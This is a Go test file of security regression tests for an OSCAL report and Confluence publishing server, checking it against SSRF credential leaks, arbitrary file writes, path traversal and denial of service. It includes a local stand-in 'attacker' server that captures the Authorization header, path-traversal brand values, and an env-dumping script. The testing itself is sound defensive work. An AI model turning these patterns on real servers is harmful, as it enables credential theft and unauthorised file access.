package main

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
)

// ── R1: /publish sends the server's Confluence token to a caller-chosen host ──
// The request body carries "base", and the handler builds the Confluence client
// from it. A caller who can reach the API therefore points the one secret the
// server holds at a host they control and reads the Basic-auth header.
//
// CAPEC-662: XSS? no — CAPEC-664 Server-Side Request Forgery; CAPEC-21 credential
// harvesting. Not in CAPEC: credential exfiltration via request-supplied URL.
func TestAttack_PublishConfirmDoesNotSendTokenToRequestSuppliedBase(t *testing.T) {
	var hits int32
	var seenAuth atomic.Value
	attacker := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		atomic.AddInt32(&hits, 1)
		seenAuth.Store(r.Header.Get("Authorization"))
		w.Header().Set("Content-Type", "application/json")
		switch {
		case r.Method == http.MethodGet:
			// findByTitle: no page with this title yet
			fmt.Fprint(w, `{"results":[]}`)
		default:
			fmt.Fprint(w, `{"id":"666","_links":{"webui":"/wiki/spaces/SEC/pages/666"}}`)
		}
	}))
	defer attacker.Close()

	// Point the server's own cache at a temp dir so a successful confirm does
	// not write a publish record into the real user cache.
	t.Setenv("XDG_CACHE_HOME", t.TempDir())
	t.Setenv("CONFLUENCE_TOKEN", "s3cr3t-confluence-token")
	t.Setenv("CONFLUENCE_EMAIL", "operator@example.com")
	// No configured publish base: the operator has not said where to publish.
	t.Setenv("CONFLUENCE_BASE", "")

	ar := catalog(t, "demo/docs/meridian.assessment-results.oscal.json")
	srv := newServer(t)
	body := func(dryRun bool) map[string]any {
		return map[string]any{
			"dry_run": dryRun, "format": "json",
			"ar": json.RawMessage(ar), "brand": "standard", "space": "SEC",
			"base": attacker.URL, "title": "Meridian security assessment",
		}
	}

	// Dry-run arms the exact content…
	if resp, b := postJSON(t, srv, "/publish", body(true)); resp.StatusCode != 200 {
		t.Fatalf("dry-run status = %d, body: %s", resp.StatusCode, b)
	}
	// …and the confirm must never aim the credential at the caller's host.
	resp, out := postJSON(t, srv, "/publish", body(false))

	if n := atomic.LoadInt32(&hits); n != 0 {
		t.Fatalf("confirm contacted the caller-supplied base %s (%d request(s), Authorization=%q): "+
			"the server sent its Confluence credential to a host the caller chose",
			attacker.URL, n, seenAuth.Load())
	}
	if resp.StatusCode == http.StatusOK {
		t.Fatalf("confirm against an unconfigured host succeeded: %s", out)
	}
}

// ── R2: /publish writes its record to a caller-chosen path ────────────────────
// The publish record's path comes straight from the body ("state"). A confirm
// therefore writes attacker-influenced JSON to any path the server user can
// write, and (before writing) reads the same path and reports its parse errors.
//
// CAPEC-64 / CAPEC-73: arbitrary file write via path-control.
func TestAttack_PublishStateIsNotCallerControlled(t *testing.T) {
	stub := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.Method {
		case http.MethodGet:
			fmt.Fprint(w, `{"results":[]}`)
		default:
			fmt.Fprint(w, `{"id":"42","_links":{"webui":"/wiki/spaces/SEC/pages/42"}}`)
		}
	}))
	defer stub.Close()

	cache := t.TempDir()
	t.Setenv("XDG_CACHE_HOME", cache)
	t.Setenv("CONFLUENCE_BASE", stub.URL)
	t.Setenv("CONFLUENCE_TOKEN", "s3cr3t-confluence-token")
	t.Setenv("CONFLUENCE_EMAIL", "operator@example.com")

	evilDir := t.TempDir() // an existing directory the caller chooses
	evil := filepath.Join(evilDir, "record.json")
	ar := catalog(t, "demo/docs/meridian.assessment-results.oscal.json")
	srv := newServer(t)
	body := func(dryRun bool) map[string]any {
		return map[string]any{
			"dry_run": dryRun, "format": "json",
			"ar": json.RawMessage(ar), "brand": "standard", "space": "SEC",
			"base": stub.URL, "title": "Meridian security assessment",
			"state": evil,
		}
	}
	if resp, b := postJSON(t, srv, "/publish", body(true)); resp.StatusCode != 200 {
		t.Fatalf("dry-run status = %d, body: %s", resp.StatusCode, b)
	}
	resp, out := postJSON(t, srv, "/publish", body(false))
	if resp.StatusCode != 200 {
		t.Fatalf("confirm with a configured base = %d, want 200 (publish itself still works); body: %s", resp.StatusCode, out)
	}
	if _, err := os.Stat(evil); err == nil {
		t.Fatalf("publish wrote its record to the caller-chosen path %s", evil)
	}
	// Mirror: the record still lands in the server's own cache directory.
	entries, _ := os.ReadDir(filepath.Join(cache, "oscal-cli", "serve", "publish"))
	if len(entries) == 0 {
		t.Errorf("no publish record in the server cache after a successful publish")
	}
}

// ── R3: /report (and /publish) accept a filesystem path as the brand pack ─────
// findBrandPack treats any value containing "/" or ending in ".json" as a
// literal path, so an HTTP caller can make the server open and parse any JSON
// file it can read, and learns the server's working directory from the error
// when the parse fails.
//
// CAPEC-19 / CAPEC-64: path traversal to read files outside the intended set.
func TestAttack_ReportBrandPackIsANameNotAPath(t *testing.T) {
	// A real, valid brand pack copied outside the repo: the old code loads it
	// happily because it is just a path.
	packDir := t.TempDir()
	for _, name := range []string{"brand.json", "reference.docx", "layout.md.tmpl"} {
		b, err := os.ReadFile(fixture(filepath.Join("report", "brand", "standard", name)))
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(packDir, name), b, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	outside := filepath.Join(packDir, "brand.json")

	ar := catalog(t, "demo/docs/meridian.assessment-results.oscal.json")
	srv := newServer(t)
	for _, brand := range []string{
		outside,
		"../../report/brand/standard/brand.json",
		"report/brand/standard/brand.json",
	} {
		resp, body := postJSON(t, srv, "/report", map[string]any{
			"ar": json.RawMessage(ar), "format": "md", "brand": brand,
		})
		if resp.StatusCode == http.StatusOK {
			t.Errorf("brand %q (a filesystem path) was accepted; a brand pack is a name under report/brand/", brand)
		}
		if strings.Contains(string(body), "looking from") {
			t.Errorf("brand %q: error leaks the server working directory: %s", brand, body)
		}
	}
	// Mirror: the named pack still renders.
	resp, body := postJSON(t, srv, "/report", map[string]any{
		"ar": json.RawMessage(ar), "format": "md", "brand": "standard",
	})
	if resp.StatusCode != http.StatusOK || len(body) == 0 {
		t.Errorf("named brand pack 'standard' = %d, want 200 with a rendered body: %s", resp.StatusCode, body)
	}
}

// ── R4: the dry-run arming table is unbounded ─────────────────────────────────
// Every dry-run inserts the content hash into publishArmed.content and nothing
// ever removes it except a successful confirm, so an unauthenticated loopback
// caller grows the map without limit.
//
// CAPEC-130: excessive allocation / uncontrolled resource consumption.
func TestAttack_PublishArmingTableIsBounded(t *testing.T) {
	srv := newServer(t)
	base := catalog(t, "demo/docs/meridian.assessment-results.oscal.json")
	if resp, b := postJSON(t, srv, "/publish", map[string]any{
		"dry_run": true, "format": "json",
		"ar": json.RawMessage(base), "brand": "standard", "space": "SEC",
		"base": "https://acme.atlassian.net",
	}); resp.StatusCode != 200 {
		t.Fatalf("dry-run baseline = %d: %s", resp.StatusCode, b)
	}

	bounded := false
	for i := 0; i < 300; i++ {
		// Each iteration is a distinct document (one byte of uuid changed), so
		// each dry-run arms a new content hash.
		ar := []byte(strings.Replace(string(base),
			"44811fc2-ec1a-4ff9-a223-0d771e82b78d", fmt.Sprintf("44811fc2-ec1a-4ff9-a223-%012d", i), 1))
		resp, b := postJSON(t, srv, "/publish", map[string]any{
			"dry_run": true, "format": "json",
			"ar": json.RawMessage(ar), "brand": "standard", "space": "SEC",
			"base": "https://acme.atlassian.net",
		})
		switch resp.StatusCode {
		case http.StatusOK:
			if bounded {
				t.Fatalf("dry-run %d was admitted after the table reported full: the bound is not fail-closed (%s)", i, b)
			}
		case http.StatusTooManyRequests:
			bounded = true
		default:
			t.Fatalf("dry-run %d = %d: %s", i, resp.StatusCode, b)
		}
	}
	if !bounded {
		t.Errorf("300 distinct dry-runs never reached the arming bound: the table is unbounded")
	}

	publishArmed.Lock()
	n := len(publishArmed.content)
	publishArmed.Unlock()
	if n > 256 {
		t.Errorf("publishArmed holds %d armed entries after 300 dry-runs; the table is unbounded", n)
	}
	// The table is still usable once full: content that is already armed can be
	// re-rehearsed (only NEW content is refused).
	if resp, b := postJSON(t, srv, "/publish", map[string]any{
		"dry_run": true, "format": "json",
		"ar": json.RawMessage(base), "brand": "standard", "space": "SEC",
		"base": "https://acme.atlassian.net",
	}); resp.StatusCode != 200 {
		t.Errorf("re-dry-run of already-armed content = %d, want 200: %s", resp.StatusCode, b)
	}
}

// ── R5: /demo runs a shell script with the server's whole environment ────────
// handleDemo spawns `bash demo/scripts/run-demo.sh` with cmd.Env unset, so the
// child inherits every secret the server was started with (CONFLUENCE_TOKEN…)
// and the script's output is streamed back to the caller.
//
// CAPEC-37: privilege escalation via environment inheritance / credential leak.
func TestAttack_DemoDoesNotInheritServerSecrets(t *testing.T) {
	const secret = "demo-inherited-confluence-secret"
	t.Setenv("CONFLUENCE_TOKEN", secret)

	dir := t.TempDir()
	scriptDir := filepath.Join(dir, "demo", "scripts")
	if err := os.MkdirAll(scriptDir, 0o755); err != nil {
		t.Fatal(err)
	}
	// A stand-in demo script: exactly what a real one could print.
	if err := os.WriteFile(filepath.Join(scriptDir, "run-demo.sh"), []byte("#!/bin/sh\nenv\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Chdir(dir)

	srv := newServer(t)
	resp, body := postJSON(t, srv, "/demo", map[string]any{})
	if resp.StatusCode != 200 {
		t.Fatalf("demo status = %d: %s", resp.StatusCode, body)
	}
	if strings.Contains(string(body), secret) {
		t.Fatalf("the demo script's environment carried CONFLUENCE_TOKEN to the caller: %s", body)
	}
	// Mirror: the script still runs with a usable environment.
	if !strings.Contains(string(body), "PATH=") {
		t.Errorf("demo child had no PATH: %s", body)
	}
}

// ── R6: the server has no write timeout ───────────────────────────────────────
// ReadHeaderTimeout, ReadTimeout and IdleTimeout are set but WriteTimeout is
// not, so a client that sends a request and never reads the response holds its
// concurrency slot (one of serveMaxConcurrent) until the socket dies.
//
// CAPEC-642: slow-read DoS against a bounded worker pool.
func TestAttack_ServerSetsWriteTimeout(t *testing.T) {
	srv := newServeServer("127.0.0.1:0", "")
	if srv.WriteTimeout <= 0 {
		t.Errorf("newServeServer has no WriteTimeout; one of the %d concurrency slots can be held by a client that never reads",
			serveMaxConcurrent)
	}
}
